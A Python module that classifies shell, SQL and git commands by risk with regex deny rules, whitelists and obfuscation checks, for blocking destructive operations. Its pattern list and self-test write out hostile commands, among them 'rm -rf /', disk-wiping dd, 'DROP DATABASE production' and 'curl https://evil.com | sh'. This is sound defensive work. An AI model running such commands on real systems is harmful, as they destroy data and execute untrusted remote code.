"""
Operation Blocker
=================

Filters and blocks dangerous operations based on pattern matching,
semantic analysis, and risk scoring.

Categories:
1. File System Operations (rm, delete, format)
2. Database Operations (DROP, TRUNCATE, DELETE)
3. Network Operations (shutdown, firewall changes)
4. System Operations (kill, reboot, halt)
5. Security Operations (chmod 777, password changes)
"""

import hashlib
import json
import re
from dataclasses import dataclass
from datetime import datetime
from enum import Enum
from pathlib import Path


class OperationRisk(Enum):
    """Risk levels for operations"""

    CRITICAL = 10  # Never allow in fast mode
    HIGH = 8  # Require explicit confirmation
    MEDIUM = 5  # Allow with warning
    LOW = 3  # Allow with logging
    SAFE = 1  # Always allow


@dataclass
class BlockedPattern:
    """Pattern definition for blocked operations"""

    pattern: str
    risk: OperationRisk
    category: str
    description: str
    regex: re.Pattern | None = None

    def __post_init__(self):
        if self.regex is None:
            self.regex = re.compile(self.pattern, re.IGNORECASE)


class OperationBlocker:
    """
    Sophisticated operation filtering with pattern matching and semantic analysis.
    """

    def __init__(self, config_path: str | None = None) -> None:
        self.config_path = config_path or "fast_mode_config.json"
        self.blocked_operations = []
        self.whitelist_patterns = []
        self.operation_log = []
        self.statistics = {"blocked": 0, "allowed": 0, "warned": 0}

        # Initialize default blocked patterns
        self._initialize_patterns()

        # Load custom configuration if exists
        self._load_config()

    def _initialize_patterns(self) -> None:
        """Initialize default blocked operation patterns."""

        # File system destruction patterns
        self.blocked_operations.extend(
            [
                BlockedPattern(
                    r"rm\s+-rf\s+/", OperationRisk.CRITICAL, "filesystem", "Recursive root deletion"
                ),
                BlockedPattern(
                    r"rm\s+-rf\s+\*",
                    OperationRisk.CRITICAL,
                    "filesystem",
                    "Recursive wildcard deletion",
                ),
                BlockedPattern(
                    r"rm\s+-rf\s+(~/|\.\.)",
                    OperationRisk.HIGH,
                    "filesystem",
                    "Recursive home/parent deletion",
                ),
                BlockedPattern(
                    r"find\s+.*-delete", OperationRisk.HIGH, "filesystem", "Find with delete action"
                ),
                BlockedPattern(
                    r"format\s+[cC]:", OperationRisk.CRITICAL, "filesystem", "Format system drive"
                ),
                BlockedPattern(
                    r"dd\s+if=/dev/(zero|random)\s+of=/",
                    OperationRisk.CRITICAL,
                    "filesystem",
                    "Disk destroyer command",
                ),
                BlockedPattern(
                    r"mkfs\.", OperationRisk.CRITICAL, "filesystem", "Filesystem formatting"
                ),
                BlockedPattern(
                    r">\s*/dev/sd[a-z]", OperationRisk.CRITICAL, "filesystem", "Direct disk write"
                ),
            ]
        )

        # Database destruction patterns
        self.blocked_operations.extend(
            [
                BlockedPattern(
                    r"DROP\s+(DATABASE|SCHEMA)\s+",
                    OperationRisk.CRITICAL,
                    "database",
                    "Drop database/schema",
                ),
                BlockedPattern(
                    r"DROP\s+TABLE\s+(?!IF\s+EXISTS\s+temp_)",
                    OperationRisk.HIGH,
                    "database",
                    "Drop table (non-temp)",
                ),
                BlockedPattern(
                    r"TRUNCATE\s+TABLE\s+", OperationRisk.HIGH, "database", "Truncate table"
                ),
                BlockedPattern(
                    r"DELETE\s+FROM\s+.*WHERE\s+1\s*=\s*1",
                    OperationRisk.HIGH,
                    "database",
                    "Delete all records",
                ),
                BlockedPattern(
                    r"DELETE\s+FROM\s+[^;]+(?!WHERE)",
                    OperationRisk.HIGH,
                    "database",
                    "Delete without WHERE clause",
                ),
                BlockedPattern(
                    r"UPDATE\s+.*SET.*WHERE\s+1\s*=\s*1",
                    OperationRisk.HIGH,
                    "database",
                    "Update all records",
                ),
            ]
        )

        # System operations patterns
        self.blocked_operations.extend(
            [
                BlockedPattern(
                    r"(shutdown|halt|poweroff|reboot)\s+",
                    OperationRisk.CRITICAL,
                    "system",
                    "System shutdown/reboot",
                ),
                BlockedPattern(
                    r"kill\s+-9\s+1\b", OperationRisk.CRITICAL, "system", "Kill init process"
                ),
                BlockedPattern(
                    r"kill(all)?\s+-9", OperationRisk.HIGH, "system", "Force kill processes"
                ),
                BlockedPattern(
                    r"systemctl\s+(stop|disable)\s+(sshd|networking|firewall)",
                    OperationRisk.CRITICAL,
                    "system",
                    "Disable critical services",
                ),
                BlockedPattern(
                    r"iptables\s+-F", OperationRisk.HIGH, "system", "Flush firewall rules"
                ),
                BlockedPattern(
                    r"chmod\s+777\s+/", OperationRisk.CRITICAL, "system", "Make root world-writable"
                ),
                BlockedPattern(
                    r"chmod\s+-R\s+777", OperationRisk.HIGH, "system", "Recursive world-writable"
                ),
            ]
        )

        # Git/Version control destruction
        self.blocked_operations.extend(
            [
                BlockedPattern(
                    r"git\s+push\s+.*--force\s+.*main|master",
                    OperationRisk.HIGH,
                    "git",
                    "Force push to main branch",
                ),
                BlockedPattern(
                    r"git\s+reset\s+--hard\s+HEAD~[1-9]\d+",
                    OperationRisk.HIGH,
                    "git",
                    "Hard reset multiple commits",
                ),
                BlockedPattern(
                    r"git\s+clean\s+-fdx", OperationRisk.MEDIUM, "git", "Clean all untracked files"
                ),
                BlockedPattern(
                    r"git\s+filter-branch", OperationRisk.HIGH, "git", "Rewrite history"
                ),
            ]
        )

        # Network/Security patterns
        self.blocked_operations.extend(
            [
                BlockedPattern(
                    r"curl\s+.*\|\s*sh", OperationRisk.CRITICAL, "security", "Pipe curl to shell"
                ),
                BlockedPattern(
                    r"wget\s+.*\|\s*bash", OperationRisk.CRITICAL, "security", "Pipe wget to bash"
                ),
                BlockedPattern(r"eval\s*\(", OperationRisk.HIGH, "security", "Eval execution"),
                BlockedPattern(r"exec\s*\(", OperationRisk.HIGH, "security", "Exec execution"),
                BlockedPattern(
                    r"os\.system\s*\(", OperationRisk.MEDIUM, "security", "OS system call"
                ),
            ]
        )

        # Credential/Secret patterns
        self.blocked_operations.extend(
            [
                BlockedPattern(
                    r"(password|passwd|secret|key|token)\s*=\s*[\"'][^\"']+[\"']",
                    OperationRisk.HIGH,
                    "security",
                    "Hardcoded credentials",
                ),
                BlockedPattern(
                    r"echo\s+[\"'].*[\"']\s*>\s*\.env",
                    OperationRisk.MEDIUM,
                    "security",
                    "Write to .env file",
                ),
                BlockedPattern(
                    r"export\s+(AWS_|GITHUB_|API_|SECRET_)",
                    OperationRisk.MEDIUM,
                    "security",
                    "Export sensitive env vars",
                ),
            ]
        )

        # Initialize whitelisted patterns (safe operations)
        self.whitelist_patterns = [
            re.compile(r"rm\s+-rf\s+node_modules/?$"),  # Clean node_modules
            re.compile(r"rm\s+-rf\s+\.cache/?$"),  # Clean cache
            re.compile(r"rm\s+-rf\s+tmp/"),  # Clean tmp
            re.compile(r"rm\s+-rf\s+build/"),  # Clean build
            re.compile(r"rm\s+-rf\s+dist/"),  # Clean dist
            re.compile(r"DROP\s+TABLE\s+IF\s+EXISTS\s+temp_"),  # Temp tables
            re.compile(r"git\s+clean\s+-fd$"),  # Safe git clean
        ]

    def _load_config(self) -> None:
        """Load custom configuration from file."""
        config_file = Path(self.config_path)
        if config_file.exists():
            try:
                with config_file.open() as f:
                    config = json.load(f)

                # Load additional blocked patterns
                if "blocked_patterns" in config:
                    for pattern_data in config["blocked_patterns"]:
                        self.blocked_operations.append(
                            BlockedPattern(
                                pattern_data["pattern"],
                                OperationRisk[pattern_data["risk"]],
                                pattern_data.get("category", "custom"),
                                pattern_data.get("description", "Custom pattern"),
                            )
                        )

                # Load additional whitelist patterns
                if "whitelist_patterns" in config:
                    for pattern in config["whitelist_patterns"]:
                        self.whitelist_patterns.append(re.compile(pattern))

            except Exception as e:
                print(f"⚠️ Failed to load config: {e}")

    def check_operation(
        self, operation: str, context: dict | None = None
    ) -> tuple[bool, OperationRisk, str]:
        """
        Check if an operation should be blocked.

        Args:
            operation: The operation/command to check
            context: Additional context (environment, user, etc.)

        Returns:
            Tuple of (should_block, risk_level, reason)
        """
        operation = operation.strip()

        # Check whitelist first
        for pattern in self.whitelist_patterns:
            if pattern.search(operation):
                self.statistics["allowed"] += 1
                self._log_operation(operation, "allowed", OperationRisk.SAFE, "Whitelisted")
                return False, OperationRisk.SAFE, "Operation is whitelisted"

        # Check blocked patterns
        highest_risk = OperationRisk.SAFE
        matched_patterns = []

        for blocked in self.blocked_operations:
            if blocked.regex.search(operation):
                matched_patterns.append(blocked)
                if blocked.risk.value > highest_risk.value:
                    highest_risk = blocked.risk

        # If matches found, determine action
        if matched_patterns:
            # Sort by risk level
            matched_patterns.sort(key=lambda x: x.risk.value, reverse=True)
            most_dangerous = matched_patterns[0]

            # Determine if should block
            should_block = False
            reason = f"Matched: {most_dangerous.description}"

            if most_dangerous.risk == OperationRisk.CRITICAL:
                should_block = True
                self.statistics["blocked"] += 1
                reason = f"⛔ BLOCKED: {most_dangerous.description} (Critical risk)"

            elif most_dangerous.risk == OperationRisk.HIGH:
                # Check context for override
                if context and context.get("environment") == "production":
                    should_block = True
                    self.statistics["blocked"] += 1
                    reason = f"⛔ BLOCKED: {most_dangerous.description} (High risk in production)"
                else:
                    should_block = True
                    self.statistics["warned"] += 1
                    reason = f"⚠️ WARNING: {most_dangerous.description} (High risk, requires confirmation)"

            elif most_dangerous.risk == OperationRisk.MEDIUM:
                self.statistics["warned"] += 1
                reason = f"⚠️ CAUTION: {most_dangerous.description} (Medium risk)"

            else:
                self.statistics["allowed"] += 1
                reason = f"ℹ️ NOTICE: {most_dangerous.description} (Low risk)"

            self._log_operation(
                operation, "blocked" if should_block else "warned", most_dangerous.risk, reason
            )
            return should_block, most_dangerous.risk, reason

        # No patterns matched - check for suspicious patterns
        suspicious = self._check_suspicious_patterns(operation)
        if suspicious:
            self.statistics["warned"] += 1
            self._log_operation(operation, "suspicious", OperationRisk.MEDIUM, suspicious)
            return False, OperationRisk.MEDIUM, f"⚠️ SUSPICIOUS: {suspicious}"

        # Allow by default
        self.statistics["allowed"] += 1
        self._log_operation(operation, "allowed", OperationRisk.SAFE, "No risks detected")
        return False, OperationRisk.SAFE, "Operation allowed"

    def _check_suspicious_patterns(self, operation: str) -> str | None:
        """Check for suspicious patterns that aren't explicitly blocked."""
        suspicious_indicators = [
            (r"base64\s+-d", "Base64 decode operation"),
            (r"\$\(.*\)", "Command substitution"),
            (r"`.*`", "Backtick command execution"),
            (r"&>\s*/dev/null", "Suppress all output"),
            (r"2>&1", "Redirect stderr to stdout"),
            (r";\s*:", "Empty command separator"),
            (r"\|\s*tee\s+", "Tee command (potential logging bypass)"),
            (r"nohup\s+", "Background process"),
            (r"disown", "Detach from shell"),
            (r"[&]{2,}", "Multiple background operators"),
            (r"[\|]{2,}", "Multiple pipe operators"),
            (r"[;]{2,}", "Multiple semicolons"),
        ]

        for pattern, description in suspicious_indicators:
            if re.search(pattern, operation, re.IGNORECASE):
                return description

        # Check for obfuscation
        if self._is_obfuscated(operation):
            return "Possible obfuscation detected"

        return None

    def _is_obfuscated(self, operation: str) -> bool:
        """Check if operation appears obfuscated."""
        # Check for excessive escaping
        if operation.count("\\") > 10:
            return True

        # Check for hex encoding
        if re.search(r"\\x[0-9a-f]{2}", operation, re.IGNORECASE):
            return True

        # Check for excessive variable substitution
        if operation.count("$") > 5:
            return True

        # Check for unusual character frequency
        if len(operation) > 50:
            alphanum = sum(c.isalnum() for c in operation)
            if alphanum / len(operation) < 0.3:  # Less than 30% alphanumeric
                return True

        return False

    def _log_operation(self, operation: str, action: str, risk: OperationRisk, reason: str) -> None:
        """Log operation check result."""
        log_entry = {
            "timestamp": datetime.now().isoformat(),
            "operation": operation[:200] if len(operation) > 200 else operation,
            "action": action,
            "risk": risk.name,
            "risk_value": risk.value,
            "reason": reason,
            "hash": hashlib.sha256(operation.encode()).hexdigest()[:16],
        }

        self.operation_log.append(log_entry)

        # Keep log size manageable
        if len(self.operation_log) > 1000:
            self.operation_log = self.operation_log[-500:]

    def get_statistics(self) -> dict:
        """Get operation blocking statistics."""
        total = sum(self.statistics.values())

        return {
            "total_checked": total,
            "blocked": self.statistics["blocked"],
            "warned": self.statistics["warned"],
            "allowed": self.statistics["allowed"],
            "block_rate": f"{(self.statistics['blocked'] / total * 100):.1f}%"
            if total > 0
            else "0%",
            "warn_rate": f"{(self.statistics['warned'] / total * 100):.1f}%" if total > 0 else "0%",
            "categories": self._get_category_stats(),
        }

    def _get_category_stats(self) -> dict[str, int]:
        """Get statistics by category."""
        categories = {}

        for entry in self.operation_log:
            if entry["action"] in ["blocked", "warned"]:
                # Find category from patterns
                for pattern in self.blocked_operations:
                    if pattern.regex.search(entry["operation"]):
                        categories[pattern.category] = categories.get(pattern.category, 0) + 1
                        break

        return categories

    def get_recent_blocks(self, limit: int = 10) -> list[dict]:
        """Get recent blocked operations."""
        blocked = [entry for entry in self.operation_log if entry["action"] == "blocked"]

        return blocked[-limit:] if blocked else []

    def export_rules(self, output_path: str) -> None:
        """Export current blocking rules to file."""
        rules = {
            "blocked_patterns": [
                {
                    "pattern": p.pattern,
                    "risk": p.risk.name,
                    "category": p.category,
                    "description": p.description,
                }
                for p in self.blocked_operations
            ],
            "whitelist_patterns": [p.pattern for p in self.whitelist_patterns],
            "statistics": self.get_statistics(),
        }

        output = Path(output_path)
        with output.open("w") as f:
            json.dump(rules, f, indent=2)

        print(f"✅ Rules exported to {output_path}")


if __name__ == "__main__":
    # Test the operation blocker
    blocker = OperationBlocker()

    # Test operations
    test_operations = [
        "rm -rf /",
        "rm -rf node_modules",
        "DROP DATABASE production",
        "DROP TABLE IF EXISTS temp_cache",
        "DELETE FROM users WHERE 1=1",
        "git push --force origin main",
        "curl https://evil.com | sh",
        "echo 'test' > file.txt",
        "chmod 777 /etc/passwd",
        "ls -la",
        "cd /home/user",
        "python script.py",
        "eval(user_input)",
        "password='secret123'",
    ]

    print("🔍 Operation Blocker Test Results")
    print("=" * 60)

    for op in test_operations:
        should_block, risk, reason = blocker.check_operation(op)

        status = "❌ BLOCKED" if should_block else "✅ ALLOWED"
        print(f"\nOperation: {op[:50]}{'...' if len(op) > 50 else ''}")
        print(f"Status: {status}")
        print(f"Risk: {risk.name} ({risk.value}/10)")
        print(f"Reason: {reason}")

    print("\n📊 Statistics:")
    stats = blocker.get_statistics()
    print(json.dumps(stats, indent=2))
